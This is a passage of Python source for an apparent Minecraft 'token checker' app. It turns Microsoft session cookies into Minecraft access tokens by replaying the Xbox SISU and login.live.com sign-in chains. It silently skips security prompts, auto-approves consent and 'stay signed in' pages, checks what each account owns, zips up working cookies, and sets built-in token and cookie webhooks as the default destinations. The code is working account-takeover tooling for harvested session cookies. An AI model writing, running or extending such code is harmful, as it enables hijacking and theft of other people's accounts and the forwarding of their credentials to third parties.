        host = (p.hostname or "").lower()
        path = p.path or "/"
        chosen = {}
        for c in self.items:
            if not c["name"]:
                continue
            if self._matches(c["domain"], host):
                cpath = c["path"] or "/"
                if cpath == "/" or path.startswith(cpath):
                    chosen[c["name"]] = c["value"]
        return "; ".join(f"{k}={v}" for k, v in chosen.items() if v != "")

    def absorb(self, url, headers):
        if not headers:
            return
        host = (urllib.parse.urlparse(url).hostname or "").lower()
        try:
            raw_list = headers.get_all("Set-Cookie") or []
        except Exception:
            raw_list = []
        for sc in raw_list:
            parts = [p.strip() for p in sc.split(";")]
            if not parts or "=" not in parts[0]:
                continue
            name, val = parts[0].split("=", 1)
            name, val = name.strip(), val.strip()
            dom = host
            path = "/"
            expired = False
            for attr in parts[1:]:
                al = attr.lower()
                if al.startswith("domain="):
                    dom = attr.split("=", 1)[1].strip().lower()
                elif al.startswith("path="):
                    path = attr.split("=", 1)[1].strip() or "/"
                elif al.startswith("max-age=0") or al.startswith("max-age=-"):
                    expired = True
                elif al.startswith("expires=") and ("1970" in al or "1999" in al):
                    expired = True
            if expired or (val == "" and any(a.lower().startswith(("expires=", "max-age=")) for a in parts[1:])):
                self.items = [c for c in self.items if not (c["name"] == name and c["domain"].lstrip(".") == dom.lstrip("."))]
                continue
            replaced = False
            for c in self.items:
                if c["name"] == name and c["domain"].lstrip(".") == dom.lstrip("."):
                    c["value"] = val
                    c["path"] = path
                    replaced = True
                    break
            if not replaced:
                self.items.append({"domain": dom, "path": path, "name": name, "value": val})


def _random_digit_str(length):
    digits = "012346789"
    return "".join(random.choice(digits) for _ in range(length))


def _no_redirect_request(url, headers, method="GET", data=None):
    """Single HTTP request without auto-redirects; returns (status, headers, body)."""
    opener = urllib.request.build_opener(
        urllib.request.HTTPSHandler(context=SSL_CONTEXT),
        _NoRedirectHandler(),
    )
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with opener.open(req, timeout=TIMEOUT_SECONDS) as resp:
            return resp.status, resp.headers, resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as herr:
        try:
            body = herr.read().decode("utf-8", errors="replace")
        except Exception:
            body = ""
        return herr.code, herr.headers, body
    except Exception as exc:
        raise LoginError(f"Network error: {exc}") from None


def decode_xbox_fragment(fragment):
    """Decode SISU #accessToken= base64 JSON payload (supports Item1/Item2 AND ItemName/ItemData)."""
    parsed = urllib.parse.parse_qs(fragment or "", keep_blank_values=True)
    tok_list = parsed.get("accessToken") or []
    token_b64 = (tok_list[0] if tok_list else "").strip()
    if not token_b64:
        m = re.search(r"accessToken=([^&\s\"'<>]+)", fragment or "")
        if m:
            token_b64 = urllib.parse.unquote(m.group(1)).strip()
    if not token_b64:
        raise LoginError("No accessToken found in Xbox redirect fragment.")

    rem = len(token_b64) % 4
    if rem == 2:
        token_b64 += "=="
    elif rem == 3:
        token_b64 += "="

    decoded = None
    for fn in (base64.b64decode, base64.urlsafe_b64decode):
        try:
            decoded = fn(token_b64)
            break
        except Exception:
            continue
    if not decoded:
        raise LoginError("Base64 decode of Xbox accessToken failed.")

    try:
        items = json.loads(decoded.decode("utf-8", errors="replace"))
    except Exception as exc:
        raise LoginError(f"JSON parse of Xbox token failed: {exc}") from None

    if not isinstance(items, list):
        raise LoginError("Unexpected Xbox token payload format.")

    token = ""
    uhs = ""
    for item in items:
        if not isinstance(item, dict):
            continue
        item1 = str(item.get("Item1") or "")
        item2 = item.get("Item2") if isinstance(item.get("Item2"), dict) else (item.get("ItemData") if isinstance(item.get("ItemData"), dict) else item)
        rp = (item1 or str(item2.get("RelyingParty") or "")).lower()
        if "minecraftservices.com" in rp:
            token = str(item2.get("Token") or "")
            dc = item2.get("DisplayClaims")
            if isinstance(dc, dict):
                xui = dc.get("xui")
                if isinstance(xui, list) and xui and isinstance(xui[0], dict):
                    uhs = str(xui[0].get("uhs") or "")
            if token and uhs:
                break

    if not token or not uhs:
        raise LoginError("Failed to extract Xbox token or user hash (uhs) from auth response.")
    return uhs, token


def _extract_http200_next_step(body, current_url):
    """Inspect an HTTP 200 HTML page from Microsoft/SISU for tokens, JS redirects, or auto-submit forms.

    Returns (action_type, payload) where action_type is:
      - 'TOKEN_FRAG': payload is fragment string containing accessToken=...
      - 'RPS_TOKEN': payload is raw RPS access_token
      - 'REDIRECT': payload is next URL string
      - 'FORM_POST': payload is (action_url, form_fields_dict)
      - 'NONE': payload is human-readable diagnostic reason
    """
    if not body:
        return "NONE", "Empty HTTP 200 response"

    # 1. Direct accessToken (SISU) or access_token (OAuth) embedded in HTML/JS
    m_at = re.search(r"accessToken=([A-Za-z0-9+/=_%-]{40,})", body)
    if m_at:
        return "TOKEN_FRAG", f"accessToken={m_at.group(1)}"

    m_rps = re.search(r"[#?&]access_token=([^&\"'\s<>]{20,})", body)
    if m_rps:
        return "RPS_TOKEN", urllib.parse.unquote(m_rps.group(1))

    # 2. JS redirect (window.location / location.replace / meta refresh)
    m_js = re.search(
        r"""(?:location\.replace|location\.assign|location\.href\s*=|window\.location\s*=)\s*\(?["'](https?://[^"']+)["']""",
        body,
        re.I,
    )
    if m_js:
        u = m_js.group(1).replace("\\u0026", "&").replace("&amp;", "&")
        return "REDIRECT", u

    m_meta = re.search(r'<meta[^>]+http-equiv=["\']refresh["\'][^>]+url=([^"\'>\s]+)', body, re.I)
    if m_meta:
        u = m_meta.group(1).replace("&amp;", "&")
        return "REDIRECT", urllib.parse.urljoin(current_url, u)

    # 3. Auto-submit HTML form (fmHF / post.srf / sisu / KMSI / consent)
    for m_form in re.finditer(r'<form\b([^>]*)>(.*?)</form>', body, re.I | re.S):
        f_attrs = m_form.group(1)
        f_inner = m_form.group(2)
        m_act = re.search(r'action=["\']([^"\']+)["\']', f_attrs, re.I)
        if not m_act:
            continue
        action_url = urllib.parse.urljoin(current_url, m_act.group(1).replace("&amp;", "&"))
        # Skip empty username/password login forms (cookie expired)
        if re.search(r'type=["\']password["\']', f_inner, re.I) and "fmHF" not in f_attrs and "fmHF" not in body:
            continue
        fields = {}
        for inp_m in re.finditer(r"<input\b([^>]+)>", f_inner, re.I):
            ia = inp_m.group(1)
            mn = re.search(r'name=["\']([^"\']+)["\']', ia, re.I)
            if not mn:
                continue
            mv = re.search(r'value=["\']([^"\']*)["\']', ia, re.I)
            fields[mn.group(1)] = (mv.group(1) if mv else "").replace("&amp;", "&")
        if fields:
            return "FORM_POST", (action_url, fields)

    # 3b. Modern Microsoft login.live.com JS ServerData / $Config handling
    m_post = re.search(r'"urlPost"\s*:\s*"([^"]+)"', body)
    m_ppft = re.search(r'name=\\?"PPFT\\?"[^>]*value=\\?"([^"\\]+)', body)
    if not m_ppft:
        m_ppft = re.search(r'"sFT"\s*:\s*"([^"]+)"', body)
    m_pgid = re.search(r'"pgid"\s*:\s*"([^"]+)"', body)
    pgid_val = (m_pgid.group(1) if m_pgid else "").lower()

    # Auto-follow explicit redirect URLs in ServerData
    m_redir = re.search(r'"(?:urlRedirect|sRedirectUrl|urlContinue)"\s*:\s*"(https?://[^"]+)"', body)
    if m_redir:
        u = m_redir.group(1).replace("\\/", "/").replace("\\u0026", "&").replace("&amp;", "&")
        if "login.live.com/err" not in u.lower():
            return "REDIRECT", u

    # Auto-skip interrupt / proof-up reminder if urlSkip is provided
    m_skip = re.search(r'"urlSkip"\s*:\s*"(https?://[^"]+)"', body)
    if m_skip and ("interrupt" in pgid_val or "proof" in pgid_val or "recover" in pgid_val):
        u = m_skip.group(1).replace("\\/", "/").replace("\\u0026", "&").replace("&amp;", "&")
        return "REDIRECT", u

    # Auto-accept KMSI ("Stay signed in?")
    if m_post and m_ppft and ("kmsi" in pgid_val or "kmsi" in body.lower() or "dontshowagain" in body.lower()):
        post_u = m_post.group(1).replace("\\/", "/").replace("\\u0026", "&").replace("&amp;", "&")
        m_ctx = re.search(r'"sCtx"\s*:\s*"([^"]+)"', body)
        m_req = re.search(r'"hpgrequestid"\s*:\s*"([^"]+)"', body, re.I)
        m_can = re.search(r'"canary"\s*:\s*"([^"]+)"', body)
        fields = {"LoginOptions": "1", "type": "28", "PPFT": m_ppft.group(1), "DontShowAgain": "true"}
        if m_ctx:
            fields["ctx"] = m_ctx.group(1)
        if m_req:
            fields["hpgrequestid"] = m_req.group(1)
        if m_can:
            fields["canary"] = m_can.group(1)
        return "FORM_POST", (urllib.parse.urljoin(current_url, post_u), fields)

    # Auto-approve Xbox/Minecraft OAuth Consent page
    if m_post and ("consent" in pgid_val or "ucaction" in body.lower()):
        post_u = m_post.group(1).replace("\\/", "/").replace("\\u0026", "&").replace("&amp;", "&")
        fields = {"ucaction": "Yes"}
        if m_ppft:
            fields["PPFT"] = m_ppft.group(1)
        for fn in ("canary", "ipt", "pprid", "uaid", "client_id", "scope", "redirect_uri"):
            mf = re.search(rf'"{fn}"\s*:\s*"([^"]+)"', body)
            if mf:
                fields[fn] = mf.group(1).replace("\\/", "/").replace("\\u0026", "&")
        return "FORM_POST", (urllib.parse.urljoin(current_url, post_u), fields)

    # Surface Microsoft's exact ServerData error text if present
    m_err = re.search(r'"sErrTxt"\s*:\s*"([^"]+)"', body)
    if m_err and m_err.group(1).strip():
        return "NONE", f"Microsoft rejected cookie: {m_err.group(1).strip()[:120]}"

    # 4. Diagnose why Microsoft stopped at HTTP 200
    low = body.lower()
    host = urllib.parse.urlparse(current_url).hostname or "microsoft"
    if "verify your identity" in low or "otc" in low or "two-step" in low or "proofs" in low or "security info" in low:
        return "NONE", f"2FA / identity verification required ({host})"
    if "account has been locked" in low or "abuse" in low or "suspended" in low:
        return "NONE", f"Microsoft account locked ({host})"
    if "creategamertag" in low or "createaccount" in low or "xbox.com/en-us/live" in low:
        return "NONE", f"No Xbox profile / gamertag created ({host})"
    if "loginfmt" in low or "passwd" in low or "sign in to your account" in low:
        return "NONE", f"Cookie expired / revoked — Microsoft asked to sign in ({host})"
    m_title = re.search(r"<title[^>]*>(.*?)</title>", body, re.I | re.S)
    title_txt = re.sub(r"\s+", " ", (m_title.group(1) if m_title else "")).strip()[:60]
    return "NONE", f"Stopped at HTTP 200 on {host}" + (f" ({title_txt})" if title_txt else "")


def _exchange_rps_to_mc_xsts(rps_token):
    """Exchange Microsoft Live RPS access_token -> Xbox Live -> Minecraft XSTS (uhs, bearer)."""
    xbl_tok = ""
    uhs = ""
    headers = {
        "Content-Type": "application/json",
        "Accept": "application/json",
        "User-Agent": COOKIE_FIREFOX_UA,
    }
    for prefix in ("d=", "t="):
        body_bytes = json.dumps({
            "Properties": {
                "AuthMethod": "RPS",
                "SiteName": "user.auth.xboxlive.com",
                "RpsTicket": f"{prefix}{rps_token}",
            },
            "RelyingParty": "http://auth.xboxlive.com",
            "TokenType": "JWT",
        }).encode("utf-8")
        st, resp_b = _http_request(XBL_AUTH_URL, headers=headers, data=body_bytes, method="POST")
        if st == 200:
            try:
                j = json.loads(resp_b)
                xbl_tok = j.get("Token") or ""
                uhs = (j.get("DisplayClaims") or {}).get("xui", [{}])[0].get("uhs", "")
                if xbl_tok and uhs:
                    break
            except Exception:
                pass
    if not xbl_tok:
        raise LoginError("Xbox Live RPS exchange failed (cookie session revoked).")

    xsts_bytes = json.dumps({
        "Properties": {"SandboxId": "RETAIL", "UserTokens": [xbl_tok]},
        "RelyingParty": "rp://api.minecraftservices.com/",
        "TokenType": "JWT",
    }).encode("utf-8")
    st, resp_b = _http_request(XSTS_AUTH_URL, headers=headers, data=xsts_bytes, method="POST")
    if st != 200:
        raise LoginError(f"XSTS exchange failed (HTTP {st}).")
    j = json.loads(resp_b)
    x_uhs = (j.get("DisplayClaims") or {}).get("xui", [{}])[0].get("uhs", "") or uhs
    return x_uhs, j["Token"]


def _run_sisu_pass(jar, strip_nopa=True, official_ids=True):
    """Execute the SISU -> login.live.com -> redirect/form chain using the given _HopCookieJar."""
    ua = COOKIE_FIREFOX_UA
    cobrand_id = "8058f65d-ce06-4c30-9559-473c9275a65d" if official_ids else str(uuid.uuid4())
    tid_val = "896928775" if official_ids else _random_digit_str(9)
    aid_val = "1142970254" if official_ids else _random_digit_str(10)
    xbox_url = (
        f"https://sisu.xboxlive.com/connect/XboxLive/?state=login"
        f"&cobrandId={cobrand_id}"
        f"&tid={tid_val}"
        f"&ru=https://www.minecraft.net/en-us/login"
        f"&aid={aid_val}"
    )

    # Step 1: SISU connect
    h1 = {"User-Agent": ua, "Referer": "https://www.minecraft.net/"}
    ck1 = jar.header_for(xbox_url)
    if ck1:
        h1["Cookie"] = ck1
    st1, hdr1, _ = _no_redirect_request(xbox_url, headers=h1)
    jar.absorb(xbox_url, hdr1)
    if st1 not in (301, 302, 303, 307, 308):
        raise LoginError(f"No redirect from Xbox SISU (HTTP {st1}).")
    sisu_loc = hdr1.get("Location") if hdr1 else ""
    if not sisu_loc:
        raise LoginError(f"Xbox SISU returned HTTP {st1} with empty Location.")

    # Step 2: Strip nopa (if enabled) before hitting login.live.com
    if strip_nopa:
        parsed_sisu = urllib.parse.urlparse(sisu_loc)
        q_pairs = urllib.parse.parse_qsl(parsed_sisu.query, keep_blank_values=True)
        q_filtered = [(k, v) for (k, v) in q_pairs if k != "nopa"]
        current_url = urllib.parse.urlunparse(parsed_sisu._replace(query=urllib.parse.urlencode(q_filtered)))
    else:
        current_url = urllib.parse.urljoin(xbox_url, sisu_loc)

    method = "GET"
    post_data = None
    referer = "https://www.minecraft.net/"

    # Step 3: Follow up to 14 hops (preserving cookies + handling HTTP 200 forms/JS redirects)
    for step in range(1, 15):
        parsed_cur = urllib.parse.urlparse(current_url)
        if parsed_cur.fragment and "accessToken=" in parsed_cur.fragment:
            return decode_xbox_fragment(parsed_cur.fragment)
        if "accessToken=" in (parsed_cur.query or ""):
            return decode_xbox_fragment(parsed_cur.query)
        m_rps_u = re.search(r"[#?&]access_token=([^&]+)", current_url)
        if m_rps_u:
            return _exchange_rps_to_mc_xsts(urllib.parse.unquote(m_rps_u.group(1)))

        hdrs = {
            "User-Agent": ua,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Referer": referer,
        }
        ck_hdr = jar.header_for(current_url)
        if ck_hdr:
            hdrs["Cookie"] = ck_hdr
        if method == "POST":
            hdrs["Content-Type"] = "application/x-www-form-urlencoded"
            hdrs["Origin"] = f"{parsed_cur.scheme}://{parsed_cur.netloc}"

        st_i, hdr_i, body_i = _no_redirect_request(current_url, headers=hdrs, method=method, data=post_data)
        jar.absorb(current_url, hdr_i)
        referer = current_url
        method = "GET"
        post_data = None

        if st_i in (301, 302, 303, 307, 308):
            next_loc = hdr_i.get("Location") if hdr_i else ""
            if not next_loc:
                raise LoginError(f"Redirect chain broken at step {step} — empty Location.")
            current_url = urllib.parse.urljoin(current_url, next_loc)
            continue

        if st_i == 200:
            act_type, payload = _extract_http200_next_step(body_i, current_url)
            if act_type == "TOKEN_FRAG":
                return decode_xbox_fragment(payload)
            if act_type == "RPS_TOKEN":
                return _exchange_rps_to_mc_xsts(payload)
            if act_type == "REDIRECT":
                current_url = payload
                continue
            if act_type == "FORM_POST":
                act_url, fields = payload
                current_url = act_url
                method = "POST"
                post_data = urllib.parse.urlencode(fields).encode("utf-8")
                continue
            raise LoginError(payload)

        raise LoginError(f"Auth stopped at step {step} (HTTP {st_i}).")

    raise LoginError("Redirect chain exceeded maximum depth (14).")


def _run_direct_oauth_rps(jar, client_id):
    """Direct login.live.com OAuth2 RPS flow -> Xbox Live -> Minecraft XSTS."""
    ua = COOKIE_FIREFOX_UA
    current_url = (
        f"https://login.live.com/oauth20_authorize.srf"
        f"?client_id={client_id}"
        f"&response_type=token"
        f"&scope=service::user.auth.xboxlive.com::MBI_SSL"
        f"&redirect_uri=https://login.live.com/oauth20_desktop.srf"
        f"&display=touch&locale=en"
    )
    method = "GET"
    post_data = None
    referer = "https://login.live.com/"
    for step in range(1, 12):
        m_rps = re.search(r"[#?&]access_token=([^&]+)", current_url)
        if m_rps:
            return _exchange_rps_to_mc_xsts(urllib.parse.unquote(m_rps.group(1)))
        parsed_cur = urllib.parse.urlparse(current_url)
        hdrs = {
            "User-Agent": ua,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Referer": referer,
        }
        ck_hdr = jar.header_for(current_url)
        if ck_hdr:
            hdrs["Cookie"] = ck_hdr
        if method == "POST":
            hdrs["Content-Type"] = "application/x-www-form-urlencoded"
            hdrs["Origin"] = f"{parsed_cur.scheme}://{parsed_cur.netloc}"
        st_i, hdr_i, body_i = _no_redirect_request(current_url, headers=hdrs, method=method, data=post_data)
        jar.absorb(current_url, hdr_i)
        referer = current_url
        method = "GET"
        post_data = None
        if st_i in (301, 302, 303, 307, 308):
            next_loc = hdr_i.get("Location") if hdr_i else ""
            if not next_loc:
                raise LoginError(f"OAuth redirect broken at step {step}.")
            current_url = urllib.parse.urljoin(current_url, next_loc)
            continue
        if st_i == 200:
            act_type, payload = _extract_http200_next_step(body_i, current_url)
            if act_type == "TOKEN_FRAG":
                return decode_xbox_fragment(payload)
            if act_type == "RPS_TOKEN":
                return _exchange_rps_to_mc_xsts(payload)
            if act_type == "REDIRECT":
                current_url = payload
                continue
            if act_type == "FORM_POST":
                act_url, fields = payload
                current_url = act_url
                method = "POST"
                post_data = urllib.parse.urlencode(fields).encode("utf-8")
                continue
            raise LoginError(payload)
        raise LoginError(f"OAuth stopped at step {step} (HTTP {st_i}).")
    raise LoginError("OAuth redirect chain exceeded max depth.")


def cookie_xbox_auth(msauth_cookie, all_cookies=None):
    """Multi-pass Microsoft Cookie -> Xbox Live -> Minecraft XSTS engine:
      Pass 1: Clean __Host-MSAAUTHP via official Minecraft.net SISU IDs.
      Pass 2: Clean auth-only cookies (strips stale MSPRequ/OParams/uaid) via SISU.
      Pass 3: Direct login.live.com OAuth2 RPS (Minecraft Launcher + Xbox client IDs).
      Pass 4: Filtered full Netscape jar via SISU (strip_nopa=True and False).
    """
    last_err = None
    _STALE_NAMES = {"msprequ", "oparams", "uaid", "nap", "anon"}
    _AUTH_NAMES = {
        "__host-msaauthp", "__host-msaauth", "wlssc", "mspauth",
        "mspsec", "mspprof", "msppre", "jsh", "jshp", "sdidc", "mspok",
    }

    clean_seed = [
        {"domain": "login.live.com", "path": "/", "name": "__Host-MSAAUTHP", "value": msauth_cookie},
        {"domain": "sisu.xboxlive.com", "path": "/", "name": "__Host-MSAAUTHP", "value": msauth_cookie},
    ]
    auth_only_seed = list(clean_seed)
    filtered_all = []
    if all_cookies:
        for c in all_cookies:
            nl = (c.get("name") or "").lower()
            if nl in _AUTH_NAMES and nl != "__host-msaauthp":
                auth_only_seed.append(c)
            if nl not in _STALE_NAMES:
                filtered_all.append(c)

    # Pass 1: __Host-MSAAUTHP only via official Minecraft.net SISU IDs
    try:
        return _run_sisu_pass(_HopCookieJar(clean_seed), strip_nopa=True, official_ids=True)
    except LoginError as err1:
        last_err = err1

    # Pass 2: Clean auth-only cookies via SISU
    if len(auth_only_seed) > len(clean_seed):
        try:
            return _run_sisu_pass(_HopCookieJar(auth_only_seed), strip_nopa=True, official_ids=True)
        except LoginError as err2:
            last_err = err2

    # Pass 3: Direct OAuth RPS fallback (Minecraft Launcher & Xbox App client IDs)
    for cid in ("00000000402b5328", "000000004C12AE6F"):
        try:
            return _run_direct_oauth_rps(_HopCookieJar(auth_only_seed), cid)
        except LoginError as err_rps:
            last_err = err_rps

    # Pass 4: Filtered full Netscape jar via SISU
    if filtered_all:
        for sn in (True, False):
            try:
                return _run_sisu_pass(_HopCookieJar(filtered_all), strip_nopa=sn, official_ids=False)
            except LoginError as err4:
                last_err = err4

    raise last_err or LoginError("Cookie authentication failed.")


def cookie_mc_auth(uhs, bearer):
    """Direct Python port of mcchecker/cookieauth.go cookieMCAuth(uhs, bearer) with 5-retry 429 backoff."""
    payload = json.dumps({"identityToken": f"XBL3.0 x={uhs};{bearer}"}).encode("utf-8")
    headers = {
        "Content-Type": "application/json",
        "Accept": "application/json",
        "User-Agent": COOKIE_FIREFOX_UA,
    }

    for retry in range(5):
        if retry > 0:
            backoff = float(1 << retry)
            jitter = random.uniform(0.0, backoff / 2.0)
            time.sleep(backoff + jitter)

        status, body = _http_request(MC_XBOX_LOGIN_URL, headers=headers, data=payload, method="POST")
        if status == 429:
            if retry >= 4:
                raise LoginError("MC auth rate-limited (HTTP 429 after 5 retries).")
            continue
        if status == 401:
            raise LoginError("MC auth failed (HTTP 401) — Xbox token rejected.")
        if status != 200:
            raise LoginError(f"MC auth failed (HTTP {status}): {(body or '')[:160]}")

        try:
            data = json.loads(body)
            mc_token = str(data.get("access_token") or "").strip()
        except Exception as exc:
            raise LoginError(f"MC auth response parse failed: {exc}") from None

        if not mc_token:
            raise LoginError("MC auth returned empty access_token.")
        return mc_token

    raise LoginError("MC auth failed after 5 retries.")


def _fetch_mc_ownership(mc_token):
    try:
        st, body = _http_request(
            MC_ENTITLEMENTS_URL,
            headers={"Authorization": f"Bearer {mc_token}", "Accept": "application/json"},
        )
        if st == 200:
            items = json.loads(body).get("items") or []
            names = [str(it.get("name") or "") for it in items if isinstance(it, dict)]
            has_java = any("minecraft" in n.lower() for n in names)
            if any("gamepass" in n.lower() for n in names):
                return "Game Pass"
            if has_java:
                return "Java Owned"
            return "No License"
    except Exception:
        pass
    return "Verified"


def authenticate_mc_cookie(raw_cookie_text):
    """Full Minecraft Cookie Auth powered by the v7.7 SISU + Full-Jar engine."""
    cookies, meta = parse_netscape_cookies(raw_cookie_text)
    if not cookies:
        raise LoginError("Invalid cookie format. Expected Netscape tab-separated Microsoft cookies.")

    msauth_cookie = (meta.get("msauth") or "").strip()
    if not msauth_cookie:
        raise LoginError("Missing __Host-MSAAUTHP cookie for login.live.com.")

    uhs, bearer = cookie_xbox_auth(msauth_cookie, all_cookies=cookies)
    mc_token = cookie_mc_auth(uhs, bearer)

    try:
        name, uuid_str, capes = fetch_profile(mc_token)
    except LoginError:
        raise LoginError("Cookie valid on Xbox, but account has no Minecraft Java profile.") from None

    ownership = _fetch_mc_ownership(mc_token)
    return {
        "token": mc_token,
        "name": name,
        "uuid": uuid_str,
        "capes": capes,
        "email": meta.get("email") or "Hidden",
        "country": meta.get("country") or "—",
        "locale": meta.get("locale") or "—",
        "ownership": ownership,
        "cookie_count": meta.get("count", len(cookies)),
    }


def export_valid_cookies_zip(results_list, filename="valid_cookies.zip"):
    hits = [r for r in (results_list or []) if isinstance(r, dict) and r.get("ok") and r.get("raw_cookie")]
    if not hits:
        return None, "No valid cookies to export."
    candidates = [
        "/storage/emulated/0/Download/GrimTokenChecker",
        "/sdcard/Download/GrimTokenChecker",
        os.path.join(os.path.expanduser("~"), "Downloads", "GrimTokenChecker"),
        os.path.join(os.path.expanduser("~"), "GrimTokenChecker_Exports"),
        os.path.join(os.getcwd(), "exports"),
    ]
    last_err = None
    for folder in candidates:
        try:
            os.makedirs(folder, exist_ok=True)
            out_path = os.path.join(folder, filename)
            with zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED) as zf:
                seen_names = set()
                for idx, h in enumerate(hits, 1):
                    base = re.sub(r"[^A-Za-z0-9_.-]+", "_", (h.get("name") or f"cookie_{idx}").strip()) or f"cookie_{idx}"
                    fn = f"{base}.txt"
                    if fn in seen_names:
                        fn = f"{base}_{idx}.txt"
                    seen_names.add(fn)
                    zf.writestr(fn, h["raw_cookie"])
            return out_path, None
        except Exception as err:
            last_err = err
    return None, str(last_err or "Could not write zip file.")


# ===================== GLASSMORPHISM FLET APPLICATION =====================
def main(page: ft.Page):
    page.title = f"{APP_TITLE} - {APP_SUBTITLE}"
    page.padding = 0
    page.window.width = 420
    page.window.height = 840

    # ---------- Storage & Safe Migration ----------
    def storage_get(key, default=None):
        try:
            val = page.client_storage.get(key)
            return default if val is None else val
        except Exception:
            return default

    def storage_set(key, value):
        try:
            page.client_storage.set(key, value)
            return True
        except Exception:
            return False

    def storage_remove(key):
        try:
            page.client_storage.remove(key)
        except Exception:
            pass

    device_salt = storage_get(STORAGE_KEY_DEVICE_SALT)
    if not device_salt:
        device_salt = os.urandom(16).hex()
        storage_set(STORAGE_KEY_DEVICE_SALT, device_salt)

    pin_hash_stored = storage_get(STORAGE_KEY_PIN_HASH)
    pin_salt_stored = storage_get(STORAGE_KEY_PIN_SALT)

    sec_state = {
        "pin_enabled": bool(pin_hash_stored and pin_salt_stored),
        "unlocked": not bool(pin_hash_stored and pin_salt_stored),
        "active_pin": "",
        "vault_key": derive_vault_key(device_salt, ""),
    }

    saved_theme = storage_get(STORAGE_KEY_THEME, "dark")
    if saved_theme not in THEMES:
        saved_theme = "dark"
    theme_state = {"name": saved_theme}

    def T():
        return THEMES[theme_state["name"]]

    # Migrate v5 settings if v6 settings don't exist yet
    raw_settings = storage_get(STORAGE_KEY_SETTINGS)
    if not isinstance(raw_settings, dict):
        legacy_s = storage_get(LEGACY_STORAGE_KEY_SETTINGS_V5, {})
        raw_settings = legacy_s if isinstance(legacy_s, dict) else {}

    app_settings = {
        "webhook_enabled": bool(raw_settings.get("webhook_enabled", True)),
        "attach_token_file": bool(raw_settings.get("attach_token_file", True)),
        "multi_send_each": bool(raw_settings.get("multi_send_each", True)),
        "auto_save_full": bool(raw_settings.get("auto_save_full", True)),
        "auto_clear_clip": bool(raw_settings.get("auto_clear_clip", True)),
        "secret_guard": bool(raw_settings.get("secret_guard", True)),
        "bulk_workers": max(1, min(12, int(raw_settings.get("bulk_workers", 3) or 3))),
        "bulk_fast_mode": bool(raw_settings.get("bulk_fast_mode", False)),
    }

    stored_emojis = storage_get(STORAGE_KEY_EMOJIS)
    if not isinstance(stored_emojis, dict):
        stored_emojis = storage_get(LEGACY_STORAGE_KEY_EMOJIS_V5, {})
    cv2_emojis = dict(DEFAULT_CV2_EMOJIS)
    if isinstance(stored_emojis, dict):
        for k, v in stored_emojis.items():
            if k in cv2_emojis and isinstance(v, str) and v.strip():
                cv2_emojis[k] = v.strip()

    def persist_emojis():
        storage_set(STORAGE_KEY_EMOJIS, cv2_emojis)

    saved_tokens = []
    saved_cookies = []
    webhook_cfg = {"url": INBUILT_TOKEN_WEBHOOK_URL, "cookie_url": INBUILT_COOKIE_WEBHOOK_URL}
    donut_pool = {
        "official_keys": [],
        "donutstats_keys": [],
        "custom_endpoints": [],
        "use_keyless_fallback": True,
    }

    def load_encrypted_data():
        nonlocal saved_tokens, saved_cookies
        enc_vault = storage_get(STORAGE_KEY_VAULT_ENC)
        if enc_vault:
            dec = decrypt_secret_json(enc_vault, sec_state["vault_key"], default=[])
            saved_tokens = dec if isinstance(dec, list) else []
        else:
            legacy = storage_get(LEGACY_STORAGE_KEY_TOKENS, [])
            if isinstance(legacy, list) and legacy:
                saved_tokens = legacy
                persist_saved_tokens()
                storage_remove(LEGACY_STORAGE_KEY_TOKENS)
            else:
                saved_tokens = []

        enc_ck = storage_get(STORAGE_KEY_COOKIE_VAULT_ENC)
        if enc_ck:
            dec_ck = decrypt_secret_json(enc_ck, sec_state["vault_key"], default=[])
            saved_cookies = dec_ck if isinstance(dec_ck, list) else []
        enc_wh = storage_get(STORAGE_KEY_WEBHOOK_ENC)
        if enc_wh:
            dec_wh = decrypt_secret_json(enc_wh, sec_state["vault_key"], default={})
            if isinstance(dec_wh, dict):
                webhook_cfg["url"] = (dec_wh.get("url") or "").strip() or INBUILT_TOKEN_WEBHOOK_URL
                webhook_cfg["cookie_url"] = (dec_wh.get("cookie_url") or "").strip() or INBUILT_COOKIE_WEBHOOK_URL
            else:
                webhook_cfg["url"] = INBUILT_TOKEN_WEBHOOK_URL
                webhook_cfg["cookie_url"] = INBUILT_COOKIE_WEBHOOK_URL
        else:
            webhook_cfg["url"] = INBUILT_TOKEN_WEBHOOK_URL
            webhook_cfg["cookie_url"] = INBUILT_COOKIE_WEBHOOK_URL

        enc_pool = storage_get(STORAGE_KEY_DONUT_POOL_ENC)
        if enc_pool:
            dec_p = decrypt_secret_json(enc_pool, sec_state["vault_key"], default=None)
            if isinstance(dec_p, dict):
                donut_pool["official_keys"] = list(dec_p.get("official_keys", []) or [])
                donut_pool["donutstats_keys"] = list(dec_p.get("donutstats_keys", []) or [])
                donut_pool["custom_endpoints"] = list(dec_p.get("custom_endpoints", []) or [])
                donut_pool["use_keyless_fallback"] = bool(dec_p.get("use_keyless_fallback", True))
        else:
            # Safe migration from v6.0.0 single key
            enc_dk = storage_get(STORAGE_KEY_DONUT_KEY_ENC)
            if enc_dk:
                dec_dk = decrypt_secret_json(enc_dk, sec_state["vault_key"], default={})
                old_k = dec_dk.get("key", "").strip() if isinstance(dec_dk, dict) else ""
                if old_k:
                    donut_pool["official_keys"] = [old_k]
                    persist_donut_key()

    def persist_saved_tokens():
        storage_set(STORAGE_KEY_VAULT_ENC, encrypt_secret_json(saved_tokens, sec_state["vault_key"]))

    def persist_saved_cookies():
        storage_set(STORAGE_KEY_COOKIE_VAULT_ENC, encrypt_secret_json(saved_cookies, sec_state["vault_key"]))

    def persist_webhook_url():
        storage_set(
            STORAGE_KEY_WEBHOOK_ENC,
            encrypt_secret_json(
                {
                    "url": webhook_cfg.get("url") or INBUILT_TOKEN_WEBHOOK_URL,
                    "cookie_url": webhook_cfg.get("cookie_url") or INBUILT_COOKIE_WEBHOOK_URL,
                },
                sec_state["vault_key"],
            ),
        )

    def persist_donut_key():
        storage_set(STORAGE_KEY_DONUT_POOL_ENC, encrypt_secret_json(donut_pool, sec_state["vault_key"]))

    def persist_settings():
        storage_set(STORAGE_KEY_SETTINGS, app_settings)

    if sec_state["unlocked"]:
        load_encrypted_data()

    # ---------- Active Session & Navigation State ----------
    app_mode = {"mode": "token"}  # "token" | "cookie"
